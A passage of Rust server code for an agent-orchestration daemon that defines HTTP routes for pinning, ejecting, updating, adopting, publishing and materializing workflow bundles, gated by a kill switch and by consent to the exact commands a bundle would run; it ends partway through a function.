//! Workflows (`/workflows/*`, `/projects/{id}/workflows/*`).

use super::*;

mod checkout_sync;
mod editor_routes;
use checkout_sync::post_workflow_sync;

pub(super) fn routes() -> Router<AppState> {
    Router::new()
        // The library is house-wide and hangs off no project; a pin belongs to a project. Pin
        // changes are a POST or DELETE on the project's side, and only publish writes into the
        // library. The visual editor writes only a project's own ejected copy (`editor_routes`).
        .route("/workflows/library", get(get_workflow_library))
        // `nucleos-core --workflow-sync <path>`: house-wide because the caller does not know which
        // project owns the path; the daemon finds out from the shared repository. In no scope
        // table: it writes.
        .route("/workflows/sync", post(post_workflow_sync))
        .route(
            "/projects/{id}/workflows",
            get(get_project_workflows).post(post_project_workflow),
        )
        .route(
            "/projects/{id}/workflows/{name}",
            delete(delete_project_workflow),
        )
        .route(
            "/projects/{id}/workflows/{name}/eject",
            post(post_project_workflow_eject),
        )
        .route(
            "/projects/{id}/workflows/{name}/update",
            post(post_project_workflow_update),
        )
        .route(
            "/projects/{id}/workflows/{name}/diff",
            get(get_project_workflow_diff),
        )
        // Put the pinned bundle's files where agents read them (`workflows/materialize.rs`); the GET
        // is a dry run. Both in no scope table: the POST writes files that govern what an agent does.
        .route(
            "/projects/{id}/workflows/{name}/materialize",
            get(get_project_workflow_materialize).post(post_project_workflow_materialize),
        )
        .route(
            "/projects/{id}/workflows/{name}/graph",
            get(get_project_workflow_graph).put(editor_routes::put_project_workflow_graph),
        )
        // Every command a bundle version would run in this project, verbatim, and which differ from
        // what it runs today; shown before the person agrees. Writes nothing, in no scope table.
        .route(
            "/projects/{id}/workflows/{name}/consent",
            get(get_project_workflow_consent),
        )
        // What this project overrides on one node, in the path so the log shows what changed.
        .route(
            "/projects/{id}/workflows/{name}/nodes/{node}",
            post(post_project_workflow_node),
        )
        // Adopting takes a folder, copies nothing and yields a pin no library can update, so it is
        // not a flag on install.
        .route(
            "/projects/{id}/workflows/adopt",
            post(post_project_workflow_adopt),
        )
        // The only door that writes into the library: one route per source (a library version, or a
        // project's own copy). Each creates an immutable version and cannot overwrite one.
        .route("/workflows/{name}/publish", post(post_workflow_publish))
        .route(
            "/projects/{id}/workflows/{name}/publish",
            post(post_project_workflow_publish),
        )
        // The visual editor's doors, on the project's own copy (`workflows/editor.rs`).
        .merge(editor_routes::routes())
}

/* ------------------------------------------------------------- workflows -- */

/// Where the library is on this machine. A machine with no home directory has none: `503` rather
/// than `500`, since nothing broke and an empty shelf would read as "nothing installed".
pub(super) fn library_or_refusal(
    state: &AppState,
) -> Result<PathBuf, (StatusCode, Json<serde_json::Value>)> {
    state
        .workflow_library
        .clone()
        .ok_or_else(|| refusal(StatusCode::SERVICE_UNAVAILABLE, "no_library"))
}

/// Every bundle on this machine, whatever any project uses.
///
/// House-wide, so under `/workflows` and not a project id.
pub(super) async fn get_workflow_library(
    State(state): State<AppState>,
) -> Result<Json<Vec<crate::workflows::Bundle>>, (StatusCode, Json<serde_json::Value>)> {
    let root = library_or_refusal(&state)?;
    tokio::task::spawn_blocking(move || crate::workflows::library(&root))
        .await
        .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
        .map(Json)
        .map_err(|error| {
            tracing::warn!(%error, "reading the workflow library failed");
            refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal")
        })
}

/// What this project uses, measured against the library as it is right now.
///
/// Measured, not replayed: a listing of the pins file alone would say `referenced` for a bundle
/// since edited, rewritten or deleted.
pub(super) async fn get_project_workflows(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<Vec<crate::workflows::Installed>>, (StatusCode, Json<serde_json::Value>)> {
    let root = resolve_project_root(&state, &id)
        .await
        .map_err(|status| refusal(status, "no_project_root"))?;
    let library = library_or_refusal(&state)?;
    let shown = "workflow_pins";
    let project_id = id.clone();
    tokio::task::spawn_blocking(move || crate::workflows::installed(&root, &project_id, &library))
        .await
        .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
        .map(Json)
        // The parser's own words, prefixed with where the pins live so the page need not know.
        .map_err(|detail| {
            (
                StatusCode::UNPROCESSABLE_ENTITY,
                Json(serde_json::json!({
                    "refusal": "unreadable_pins",
                    "detail": format!("{shown}: {detail}"),
                })),
            )
        })
}

#[derive(Deserialize)]
pub(super) struct InstallRequest {
    pub(super) name: String,
    pub(super) version: String,
    /// The digest of the consent listing the person was shown (`consent::digest`). Required when
    /// the bundle has a command node that is new or changed; see [`require_consent`].
    #[serde(default)]
    pub(super) consent_digest: Option<String>,
}

/// Turn a `workflows::Refused` into the status code that matches what it says.
pub(super) fn workflow_status(refused: &crate::workflows::Refused) -> (StatusCode, &'static str) {
    match refused {
        crate::workflows::Refused::NoSuchBundle => (StatusCode::NOT_FOUND, "no_such_bundle"),
        crate::workflows::Refused::NotInstalled => (StatusCode::NOT_FOUND, "not_installed"),
        crate::workflows::Refused::BadName => (StatusCode::UNPROCESSABLE_ENTITY, "bad_name"),
        crate::workflows::Refused::AlreadyEjected => (StatusCode::CONFLICT, "already_ejected"),
        // 409 with its own name: the copy came from elsewhere than an eject, which decides what the
        // page offers next.
        crate::workflows::Refused::Adopted => (StatusCode::CONFLICT, "adopted"),
        // 404 and not 422: the bundle is fine, it has no graph yet.
        crate::workflows::Refused::NoGraph => (StatusCode::NOT_FOUND, "no_graph"),
        crate::workflows::Refused::InvalidGraph(_) => {
            (StatusCode::UNPROCESSABLE_ENTITY, "invalid_graph")
        }
        // 409: the version exists and is immutable.
        crate::workflows::Refused::AlreadyPublished => (StatusCode::CONFLICT, "already_published"),
        crate::workflows::Refused::NotEjected => (StatusCode::CONFLICT, "not_ejected"),
        crate::workflows::Refused::Io(_) => (StatusCode::INTERNAL_SERVER_ERROR, "internal"),
    }
}

pub(super) fn workflow_refusal(
    refused: crate::workflows::Refused,
) -> (StatusCode, Json<serde_json::Value>) {
    let (status, name) = workflow_status(&refused);
    (
        status,
        Json(serde_json::json!({ "refusal": name, "detail": refused.to_string() })),
    )
}

/// Find one bundle in the library, or say which half is missing.
pub(super) fn bundle_or_refusal(
    library: &std::path::Path,
    name: &str,
    version: Option<&str>,
) -> Result<crate::workflows::Bundle, crate::workflows::Refused> {
    if !crate::workflows::valid_name(name) {
        return Err(crate::workflows::Refused::BadName);
    }
    let shelf = crate::workflows::library(library)
        .map_err(|e| crate::workflows::Refused::Io(e.to_string()))?;
    let mut candidates: Vec<_> = shelf
        .into_iter()
        .filter(|bundle| bundle.name == name)
        .filter(|bundle| version.is_none_or(|wanted| bundle.version == wanted))
        .collect();
    // Newest last, so a `None` version means the latest.
    candidates.sort_by(|a, b| crate::workflows::compare_versions(&a.version, &b.version));
    candidates
        .pop()
        .ok_or(crate::workflows::Refused::NoSuchBundle)
}

/// Every route below writes this project's pins (the `workflow_pins` settings document), so each
/// checks the kill switch first: one of them copies a bundle into `.nucleos/workflows/`, bytes in
/// the project's folder, unlike `POST /commands`, which writes only a database row.
///
/// Answers the project root (where an ejected copy goes) and the library.
pub(super) async fn workflow_write_root(
    state: &AppState,
    id: &str,
) -> Result<(PathBuf, PathBuf), (StatusCode, Json<serde_json::Value>)> {
    let halted = crate::governance::autopilot::kill_switch_engaged(&state.pool)
        .await
        .unwrap_or(true)
        || crate::governance::autopilot::scoped_kill_engaged(&state.pool, "project", id)
            .await
            .unwrap_or(true);
    if halted {
        return Err(refusal(StatusCode::LOCKED, "kill_switch"));
    }
    let root = resolve_project_root(state, id)
        .await
        .map_err(|status| refusal(status, "no_project_root"))?;
    Ok((root, library_or_refusal(state)?))
}

/// Pin a bundle to this project.
///
/// The version is required, unlike the update route: a name alone would mean something different
/// next week, which a pin exists to prevent.
pub(super) async fn post_project_workflow(
    State(state): State<AppState>,
    Path(id): Path<String>,
    Json(body): Json<InstallRequest>,
) -> Result<StatusCode, (StatusCode, Json<serde_json::Value>)> {
    let (root, library) = workflow_write_root(&state, &id).await?;
    consent_gate(
        root.clone(),
        id.clone(),
        library.clone(),
        body.name.clone(),
        Some(body.version.clone()),
        body.consent_digest.clone(),
    )
    .await?;
    let state_dir = project_state_dir(&state, &id)?;
    let project_id = id.clone();
    let agents_home = agents_home(&state);

    let lookup_library = library.clone();
    let bundle = tokio::task::spawn_blocking(move || {
        let bundle = bundle_or_refusal(&lookup_library, &body.name, Some(&body.version))?;
        check_bundle_agent_facts(&bundle, agents_home.as_deref())?;
        Ok::<_, crate::workflows::Refused>(bundle)
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map_err(workflow_refusal)?;
    crate::workflows::install(&state.pool, &project_id, &bundle)
        .await
        .map_err(workflow_refusal)?;
    let placed =
        materialize_after_pin(&root, &project_id, &state_dir, &library, &bundle.name).await;
    let installed = bundle;

    workflow_feed(
        &state,
        &project_id,
        &format!(
            "{}@{} installed from the app{placed}",
            installed.name, installed.version
        ),
    )
    .await;
    Ok(StatusCode::NO_CONTENT)
}

/// Where the installed agent packages live, `<machine root>/agents`; `None` with no machine root.
fn agents_home(state: &AppState) -> Option<PathBuf> {
    state
        .machine_config_root
        .as_ref()
        .map(|root| root.join("agents"))
}

/// Refuse a bundle whose decisions compare an agent node's fact to a value that agent never
/// declares (`workflows::graph::check_agent_facts`), before it is pinned.
///
/// Lenient about anything else: no graph or an unparseable one passes (`consent_gate` reports
/// parse failures), and an agent not installed or lacking `output.md` is skipped, so install order
/// does not matter.
fn check_bundle_agent_facts(
    bundle: &crate::workflows::Bundle,
    agents_home: Option<&std::path::Path>,
) -> Result<(), crate::workflows::Refused> {
    let Some(graph) = graph_in(std::path::Path::new(&bundle.path)) else {
        return Ok(());
    };
    crate::workflows::graph::check_agent_facts(&graph, |reference| {
        let home = agents_home?;
        let reference = crate::agents::package::PackageRef::parse(reference).ok()?;
        let package = crate::agents::package::load_installed(home, &reference).ok()?;
        crate::agents::output::parse_output_md(&package.output_md).ok()
    })
    .map_err(crate::workflows::Refused::InvalidGraph)
}

/// This project's materialization record, `~/.nucleos/projects/<id>/materialized.yaml`.
pub(super) fn materialized_record(
    state: &AppState,
    id: &str,
) -> Result<PathBuf, (StatusCode, Json<serde_json::Value>)> {
    Ok(project_state_dir(state, id)?.join(crate::project::state::MATERIALIZED_FILE))
}

/// Put a just-pinned workflow's files into the project, and say in a few words what happened.
///
/// Runs after the pin and never undoes it: a file that could not be placed, or was left alone
/// because it was edited, is reported in the feed line's tail (`GET .../materialize` has the rest).
pub(super) async fn materialize_after_pin(
    root: &std::path::Path,
    project_id: &str,
    state_dir: &std::path::Path,
    library: &std::path::Path,
    name: &str,
) -> String {
    use crate::workflows::materialize;
    let record = state_dir.join(crate::project::state::MATERIALIZED_FILE);
    let (root, project_id, state_dir) = (
        root.to_path_buf(),
        project_id.to_string(),
        state_dir.to_path_buf(),
    );
    let (library, only) = (library.to_path_buf(), name.to_string());
    let synced = tokio::task::spawn_blocking(move || {
        materialize::sync(
            &root,
            &project_id,
            &state_dir,
            &library,
            &record,
            Some(&only),
            materialize::Mode::Apply,
        )
    })
    .await
    .unwrap_or_else(|error| Err(error.to_string()));
    match synced {
        Ok(outcomes) => outcomes
            .into_iter()
            .find_map(|outcome| match (outcome.report, outcome.error) {
                (_, Some(error)) => Some(format!("; its files could not all be placed: {error}")),
                (Some(report), None) if !report.is_empty() => {
                    Some(format!("; files — {}", report.summary()))
                }
                _ => None,
            })
            .unwrap_or_default(),
        Err(error) => {
            tracing::warn!(%error, workflow = name, "a workflow was pinned and its files were not placed");
            format!("; its files were not placed: {error}")
        }
    }
}

/// Stop using a workflow, and take back the files it placed in the project.
///
/// The pin goes first (a project not using `name` is refused before a file is touched), then
/// `workflows::materialize::unmaterialize` removes every file the record says this workflow wrote
/// and that is unchanged, including the managed block in `AGENTS.md`. Edited or missing files stay
/// under `kept`.
///
/// Only the project's own root is cleaned; a synced worktree keeps its copies. Never deletes an
/// ejected copy (see `workflows::uninstall`). A cleanup that could not run leaves the pin gone and
/// the answer carries `error`.
pub(super) async fn delete_project_workflow(
    State(state): State<AppState>,
    Path((id, name)): Path<(String, String)>,
) -> Result<Json<serde_json::Value>, (StatusCode, Json<serde_json::Value>)> {
    let (root, _) = workflow_write_root(&state, &id).await?;
    let record = materialized_record(&state, &id)?;
    let stopped = name.clone();

    crate::workflows::uninstall(&state.pool, &id, &name)
        .await
        .map_err(workflow_refusal)?;
    let cleaned = tokio::task::spawn_blocking(move || {
        crate::workflows::materialize::unmaterialize(&root, &record, &name)
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?;

    let (removal, error) = match cleaned {
        Ok(removal) => (removal, None),
        Err(error) => {
            tracing::warn!(%error, workflow = %stopped, "a workflow was stopped and its files were not removed");
            (Default::default(), Some(error))
        }
    };
    let tail = match (&error, removal.removed.len(), removal.kept.len()) {
        (Some(error), _, _) => format!("; its files were not removed: {error}"),
        (None, 0, 0) => String::new(),
        (None, removed, 0) => format!("; {removed} of its files removed"),
        (None, removed, kept) => {
            format!("; {removed} of its files removed, {kept} left in place")
        }
    };
    workflow_feed(
        &state,
        &id,
        &format!("{stopped} is no longer used here{tail}"),
    )
    .await;
    Ok(Json(serde_json::json!({
        "removed": removal.removed,
        "kept": removal.kept,
        "error": error,
    })))
}

/// Take a copy, and stop receiving updates.
///
/// Puts a whole tree in the project's repository. Refuses rather than overwriting an existing
/// copy, whose edits are the reason it exists.
pub(super) async fn post_project_workflow_eject(
    State(state): State<AppState>,
    Path((id, name)): Path<(String, String)>,
) -> Result<StatusCode, (StatusCode, Json<serde_json::Value>)> {
    let (root, library) = workflow_write_root(&state, &id).await?;
    let now = chrono::Utc::now();
    let ejected = name.clone();

    // The pinned version, not the newest: copying something else would be an unrequested upgrade.
    let pinned = crate::project::rules::pins(&id)
        .map_err(|error| workflow_refusal(crate::workflows::Refused::Io(error.to_string())))?
        .workflows
        .into_iter()
        .find(|pin| pin.name == name)
        .ok_or_else(|| workflow_refusal(crate::workflows::Refused::NotInstalled))?;
    let bundle = tokio::task::spawn_blocking(move || {
        bundle_or_refusal(&library, &name, Some(&pinned.version))
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map_err(workflow_refusal)?;
    crate::workflows::eject(&state.pool, &root, &id, &bundle, now)
        .await
        .map_err(workflow_refusal)?;

    workflow_feed(
        &state,
        &id,
        &format!("{ejected} ejected: this project now has its own copy"),
    )
    .await;
    Ok(StatusCode::NO_CONTENT)
}

#[derive(Deserialize)]
pub(super) struct UpdateRequest {
    /// Absent means the newest the library has.
    #[serde(default)]
    pub(super) version: Option<String>,
    /// The digest of the consent listing the person was shown; see [`require_consent`].
    #[serde(default)]
    pub(super) consent_digest: Option<String>,
}

/// Take the origin's current bytes.
///
/// For a referenced workflow this re-stamps the pin; for an ejected one it replaces the project's
/// copy.
pub(super) async fn post_project_workflow_update(
    State(state): State<AppState>,
    Path((id, name)): Path<(String, String)>,
    Json(body): Json<UpdateRequest>,
) -> Result<StatusCode, (StatusCode, Json<serde_json::Value>)> {
    let (root, library) = workflow_write_root(&state, &id).await?;
    consent_gate(
        root.clone(),
        id.clone(),
        library.clone(),
        name.clone(),
        body.version.clone(),
        body.consent_digest.clone(),
    )
    .await?;
    let state_dir = project_state_dir(&state, &id)?;
    let now = chrono::Utc::now();
    let project_id = id.clone();
    let agents_home = agents_home(&state);

    let lookup_library = library.clone();
    let bundle = tokio::task::spawn_blocking(move || {
        let bundle = bundle_or_refusal(&lookup_library, &name, body.version.as_deref())?;
        check_bundle_agent_facts(&bundle, agents_home.as_deref())?;
        Ok::<_, crate::workflows::Refused>(bundle)
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map_err(workflow_refusal)?;
    crate::workflows::update(&state.pool, &root, &project_id, &bundle, now)
        .await
        .map_err(workflow_refusal)?;
    let placed =
        materialize_after_pin(&root, &project_id, &state_dir, &library, &bundle.name).await;

    workflow_feed(
        &state,
        &project_id,
        &format!(
            "{}@{} taken from the library{placed}",
            bundle.name, bundle.version
        ),
    )
    .await;
    Ok(StatusCode::NO_CONTENT)
}

/// What this project's copy has that the origin does not.
#[derive(serde::Serialize)]
pub(super) struct WorkflowDiff {
    /// The bundle version both sides were measured against.
    pub(super) origin_version: String,
    pub(super) changes: Vec<crate::workflows::FileChange>,
    /// Files identical in both, counted rather than listed.
    pub(super) unchanged: usize,
}

/// The diff, file by file. Only for an ejected workflow: a referenced bundle has no second copy,
/// and an empty list would read as "your copy matches".
pub(super) async fn get_project_workflow_diff(
    State(state): State<AppState>,
    Path((id, name)): Path<(String, String)>,
) -> Result<Json<WorkflowDiff>, (StatusCode, Json<serde_json::Value>)> {
    let root = resolve_project_root(&state, &id)
        .await
        .map_err(|status| refusal(status, "no_project_root"))?;
    let library = library_or_refusal(&state)?;

    tokio::task::spawn_blocking(move || {
        let pinned = crate::project::rules::pins(&id)
            .map_err(|error| crate::workflows::Refused::Io(error.to_string()))?
            .workflows
            .into_iter()
            .find(|pin| pin.name == name)
            .ok_or(crate::workflows::Refused::NotInstalled)?;
        let mine = crate::workflows::copy_path(&root, &pinned)
            .filter(|path| path.is_dir())
            .ok_or(crate::workflows::Refused::NotInstalled)?;
        let bundle = bundle_or_refusal(&library, &name, Some(&pinned.version))?;

        let mine = crate::workflows::file_hashes(&mine)
            .map_err(|e| crate::workflows::Refused::Io(e.to_string()))?;
        let theirs = crate::workflows::file_hashes(std::path::Path::new(&bundle.path))
            .map_err(|e| crate::workflows::Refused::Io(e.to_string()))?;
        let changes = crate::workflows::compare(&mine, &theirs);
        Ok::<_, crate::workflows::Refused>(WorkflowDiff {
            origin_version: bundle.version,
            unchanged: mine.len()
                - changes
                    .iter()
                    .filter(|c| c.change != crate::workflows::Change::Removed)
                    .count(),
            changes,
        })
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map(Json)
    .map_err(workflow_refusal)
}

/// The graph a project's canvas draws, with this project's overlay painted on.
#[derive(serde::Serialize)]
pub(super) struct GraphView {
    /// Which copy this came out of: `project` for an ejected workflow, `library` otherwise (shared
    /// by every project that references the bundle).
    pub(super) source: &'static str,
    pub(super) version: String,
    #[serde(flatten)]
    pub(super) resolved: crate::workflows::graph::Resolved,
}

/// What this project's workflow looks like, ready to be drawn.
///
/// The graph comes from the copy the project actually uses: the project's folder for an ejected or
/// adopted workflow, the library otherwise. `no_graph` is a refusal of its own: a bundle with no
/// sequence yet is an ordinary halfway state, not a parse failure.
pub(super) async fn get_project_workflow_graph(
    State(state): State<AppState>,
    Path((id, name)): Path<(String, String)>,
) -> Result<Json<GraphView>, (StatusCode, Json<serde_json::Value>)> {
    let root = resolve_project_root(&state, &id)
        .await
        .map_err(|status| refusal(status, "no_project_root"))?;
    let library = library_or_refusal(&state)?;

    tokio::task::spawn_blocking(move || {
        let pinned = crate::project::rules::pins(&id)
            .map_err(|error| crate::workflows::Refused::Io(error.to_string()))?
            .workflows
            .into_iter()
            .find(|pin| pin.name == name)
            .ok_or(crate::workflows::Refused::NotInstalled)?;

        // `copy_path` and not `ejected_path`: an adopted workflow's copy is the folder the project
        // already had.
        let mine = crate::workflows::copy_path(&root, &pinned).filter(|path| path.is_dir());
        let (source, from) = match mine {
            Some(path) => ("project", path),
            None => (
                "library",
                std::path::PathBuf::from(
                    bundle_or_refusal(&library, &name, Some(&pinned.version))?.path,
                ),
            ),
        };

        let text = std::fs::read_to_string(from.join(crate::workflows::graph::GRAPH_FILE))
            .map_err(|error| match error.kind() {
                std::io::ErrorKind::NotFound => crate::workflows::Refused::NoGraph,
                _ => crate::workflows::Refused::Io(error.to_string()),
            })?;
        let graph = crate::workflows::graph::parse(&text)
            .map_err(crate::workflows::Refused::InvalidGraph)?;

        Ok::<_, crate::workflows::Refused>(GraphView {
            source,
            version: pinned.version,
            resolved: crate::workflows::graph::resolve(&graph, &pinned.nodes),
        })
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map(Json)
    .map_err(workflow_refusal)
}

#[derive(Deserialize)]
pub(super) struct ConsentQuery {
    /// The version about to be installed or updated to. Absent means the newest the library has.
    #[serde(default)]
    pub(super) version: Option<String>,
}

/// Read a graph out of a bundle folder, or `None` when there is no readable graph in it.
fn graph_in(dir: &std::path::Path) -> Option<crate::workflows::graph::Graph> {
    let text = std::fs::read_to_string(dir.join(crate::workflows::graph::GRAPH_FILE)).ok()?;
    crate::workflows::graph::parse(&text).ok()
}

/// The consent listing for installing or updating `name` to `version` (newest when `None`), the
/// computation behind `GET .../consent` and behind the digest the POSTs check.
fn compute_consent(
    root: &std::path::Path,
    project_id: &str,
    library: &std::path::Path,
    name: &str,
    version: Option<&str>,
) -> Result<crate::workflows::consent::Consent, crate::workflows::Refused> {
    let target = bundle_or_refusal(library, name, version)?;
    let target_graph = match std::fs::read_to_string(
        std::path::Path::new(&target.path).join(crate::workflows::graph::GRAPH_FILE),
    ) {
        Ok(text) => crate::workflows::graph::parse(&text)
            .map_err(crate::workflows::Refused::InvalidGraph)?,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
            crate::workflows::graph::Graph::default()
        }
        Err(error) => return Err(crate::workflows::Refused::Io(error.to_string())),
    };

    let pinned = crate::project::rules::pins(project_id)
        .map_err(|error| crate::workflows::Refused::Io(error.to_string()))?
        .workflows
        .into_iter()
        .find(|pin| pin.name == name);

    let baseline = match &pinned {
        None => None,
        Some(pin) => {
            let mine = crate::workflows::copy_path(root, pin).filter(|path| path.is_dir());
            let (source, graph) = match mine {
                Some(path) => ("project", graph_in(&path)),
                None => (
                    "library",
                    bundle_or_refusal(library, name, Some(&pin.version))
                        .ok()
                        .and_then(|bundle| graph_in(std::path::Path::new(&bundle.path))),
                ),
            };
            Some((pin.version.clone(), source, graph.unwrap_or_default()))
        }
    };
    let overlay = pinned
        .as_ref()
        .map(|pin| pin.nodes.clone())
        .unwrap_or_default();

    Ok::<_, crate::workflows::Refused>(crate::workflows::consent::consent(
        &target.version,
        &target_graph,
        baseline
            .as_ref()
            .map(|(version, source, graph)| (version.as_str(), *source, graph)),
        &overlay,
    ))
}

/// Refuse with `422 consent_required` unless the person agreed to exactly these commands.
///
/// The listing is recomputed at POST time, so a bundle edited since the listing no longer matches
/// the digest sent back and the person is asked again. Nothing new or changed needs no digest. The
/// body is the `Consent` plus `refusal` and the `digest` that would be accepted.
fn require_consent(
    consent: &crate::workflows::consent::Consent,
    given: Option<&str>,
) -> Result<(), (StatusCode, Json<serde_json::Value>)> {
    use crate::workflows::consent::{digest, needs_ack};
    let expected = digest(consent);
    if !needs_ack(consent) || given == Some(expected.as_str()) {
        return Ok(());
    }
    let mut body = serde_json::to_value(consent).unwrap_or_else(|_| serde_json::json!({}));
    if let Some(map) = body.as_object_mut() {
        map.insert("refusal".into(), "consent_required".into());
        map.insert("digest".into(), expected.into());
    }
    Err((StatusCode::UNPROCESSABLE_ENTITY, Json(body)))
}

/// [`compute_consent`] off the async thread, for the three POSTs that enforce it.
async fn consent_gate(
    root: PathBuf,
    project_id: String,
    library: PathBuf,
    name: String,
    version: Option<String>,
    given: Option<String>,
) -> Result<(), (StatusCode, Json<serde_json::Value>)> {
    let consent = tokio::task::spawn_blocking(move || {
        compute_consent(&root, &project_id, &library, &name, version.as_deref())
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map_err(workflow_refusal)?;
    require_consent(&consent, given.as_deref())
}

/// What installing or updating to this version would let run, so the person can agree to exactly
/// that.
///
/// The target is the library's bundle; the baseline is the copy the project runs today (its own
/// folder, else the library's pinned version). No pin means no baseline, so every command is new.
///
/// A target with no graph lists nothing; one that does not parse is refused with the parser's
/// words. A baseline that will not parse is treated as empty, erring toward showing more as new.
pub(super) async fn get_project_workflow_consent(
    State(state): State<AppState>,
    Path((id, name)): Path<(String, String)>,
    Query(query): Query<ConsentQuery>,
) -> Result<Json<crate::workflows::consent::Consent>, (StatusCode, Json<serde_json::Value>)> {
    let root = resolve_project_root(&state, &id)
        .await
        .map_err(|status| refusal(status, "no_project_root"))?;
    let library = library_or_refusal(&state)?;

    tokio::task::spawn_blocking(move || {
        compute_consent(&root, &id, &library, &name, query.version.as_deref())
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map(Json)
    .map_err(workflow_refusal)
}

#[derive(Deserialize)]
pub(super) struct OverlayRequest {
    /// Absent means inherit, distinct from an explicit `false`.
    #[serde(default)]
    pub(super) disabled: Option<bool>,
    #[serde(default)]
    pub(super) model: Option<String>,
    #[serde(default)]
    pub(super) tool: Option<String>,
    #[serde(default)]
    pub(super) command: Option<String>,
}

/// Change what this project overrides on one node — or clear it back to inherited.
///
/// A write to the project's `workflow_pins`, so the stop applies. A body with everything absent
/// clears the row: going back to the bundle's values is an empty request, not a second route.
pub(super) async fn post_project_workflow_node(
    State(state): State<AppState>,
    Path((id, name, node)): Path<(String, String, String)>,
    Json(body): Json<OverlayRequest>,
) -> Result<StatusCode, (StatusCode, Json<serde_json::Value>)> {
    workflow_write_root(&state, &id).await?;
    let said = format!("{name}/{node} overridden in this project");

    let overlay = crate::workflows::NodeOverlay {
        disabled: body.disabled,
        // Empty means stop overriding, not "the empty model".
        model: body.model.filter(|value| !value.trim().is_empty()),
        tool: body.tool.filter(|value| !value.trim().is_empty()),
        command: body.command.filter(|value| !value.trim().is_empty()),
    };

    crate::workflows::set_overlay(&state.pool, &id, &name, &node, Some(overlay))
        .await
        .map_err(workflow_refusal)?;

    workflow_feed(&state, &id, &said).await;
    Ok(StatusCode::NO_CONTENT)
}

#[derive(Deserialize)]
pub(super) struct AdoptRequest {
    /// What to call it; an adopted folder has no published name.
    pub(super) name: String,
    /// The folder, relative to the project root — `.ai`, `.claude`.
    pub(super) path: String,
    /// The digest of the consent listing the person was shown; see [`require_consent`].
    #[serde(default)]
    pub(super) consent_digest: Option<String>,
}

/// The consent listing for adopting `path` (relative to `root`): the folder's own graph, with no
/// baseline. A folder with no readable graph, or a path that leaves the project, lists nothing;
/// `workflows::adopt` refuses the second itself.
fn adopt_consent(root: &std::path::Path, path: &str) -> crate::workflows::consent::Consent {
    let relative = std::path::Path::new(path);
    let stays_inside = !path.trim().is_empty()
        && relative
            .components()
            .all(|part| matches!(part, std::path::Component::Normal(_)));
    let graph = if stays_inside {
        graph_in(&root.join(relative)).unwrap_or_default()
    } else {
        crate::workflows::graph::Graph::default()
    };
    crate::workflows::consent::consent("adopted", &graph, None, &Default::default())
}

/// Record a folder this project already has as its workflow.
///
/// Copies nothing and writes nothing into the folder: one pin only. With no library origin it is
/// ejected from birth and can never be updated.
pub(super) async fn post_project_workflow_adopt(
    State(state): State<AppState>,
    Path(id): Path<String>,
    Json(body): Json<AdoptRequest>,
) -> Result<StatusCode, (StatusCode, Json<serde_json::Value>)> {
    let (root, _) = workflow_write_root(&state, &id).await?;
    // Its command nodes are all new, so the person agrees to them like any install.
    let consent = adopt_consent(&root, &body.path);
    require_consent(&consent, body.consent_digest.as_deref())?;
    let now = chrono::Utc::now();
    let said = format!("{} adopted as this project's workflow", body.path);

    crate::workflows::adopt(&state.pool, &root, &id, &body.name, &body.path, now)
        .await
        .map_err(workflow_refusal)?;

    workflow_feed(&state, &id, &said).await;
    Ok(StatusCode::NO_CONTENT)
}

#[derive(Deserialize)]
pub(super) struct PublishLibraryRequest {
    /// The library version to copy from. Absent means the newest the library has.
    #[serde(default)]
    pub(super) from_version: Option<String>,
    /// The new version. Required and never defaulted.
    pub(super) version: String,
}

#[derive(Deserialize)]
pub(super) struct PublishProjectRequest {
    pub(super) version: String,
}

/// Publish a new version of a library workflow, from another version of it. Nothing is pinned or
/// changed in any project.
pub(super) async fn post_workflow_publish(
    State(state): State<AppState>,
    Path(name): Path<String>,
    Json(body): Json<PublishLibraryRequest>,
) -> Result<(StatusCode, Json<crate::workflows::Bundle>), (StatusCode, Json<serde_json::Value>)> {
    // Kill switch applies though no project is involved: this writes bytes agents will be given.
    let halted = crate::governance::autopilot::kill_switch_engaged(&state.pool)
        .await
        .unwrap_or(true);
    if halted {
        return Err(refusal(StatusCode::LOCKED, "kill_switch"));
    }
    let library = library_or_refusal(&state)?;

    let published = tokio::task::spawn_blocking(move || {
        let from = bundle_or_refusal(&library, &name, body.from_version.as_deref())?;
        let source = std::path::Path::new(&from.path);
        crate::workflows::publish(&library, source, &name, &body.version)
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map_err(workflow_refusal)?;

    Ok((StatusCode::CREATED, Json(published)))
}

/// Publish this project's own copy of a workflow as a new library version. The project's pin is
/// not touched; following the new version is a separate `install`.
pub(super) async fn post_project_workflow_publish(
    State(state): State<AppState>,
    Path((id, name)): Path<(String, String)>,
    Json(body): Json<PublishProjectRequest>,
) -> Result<(StatusCode, Json<crate::workflows::Bundle>), (StatusCode, Json<serde_json::Value>)> {
    let (root, library) = workflow_write_root(&state, &id).await?;
    let said = format!("{name} published to the library as {}", body.version);

    let project_id = id.clone();
    let published = tokio::task::spawn_blocking(move || {
        crate::workflows::publish_from_project(&root, &project_id, &library, &name, &body.version)
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map_err(workflow_refusal)?;

    workflow_feed(&state, &id, &said).await;
    Ok((StatusCode::CREATED, Json(published)))
}

/// Materialize one pinned workflow in `root`, or say only what it would do.
///
/// The pin is looked up first so a workflow this project does not use is a 404 `not_installed`.
pub(super) fn materialize_one(
    root: &std::path::Path,
    project_id: &str,
    state_dir: &std::path::Path,
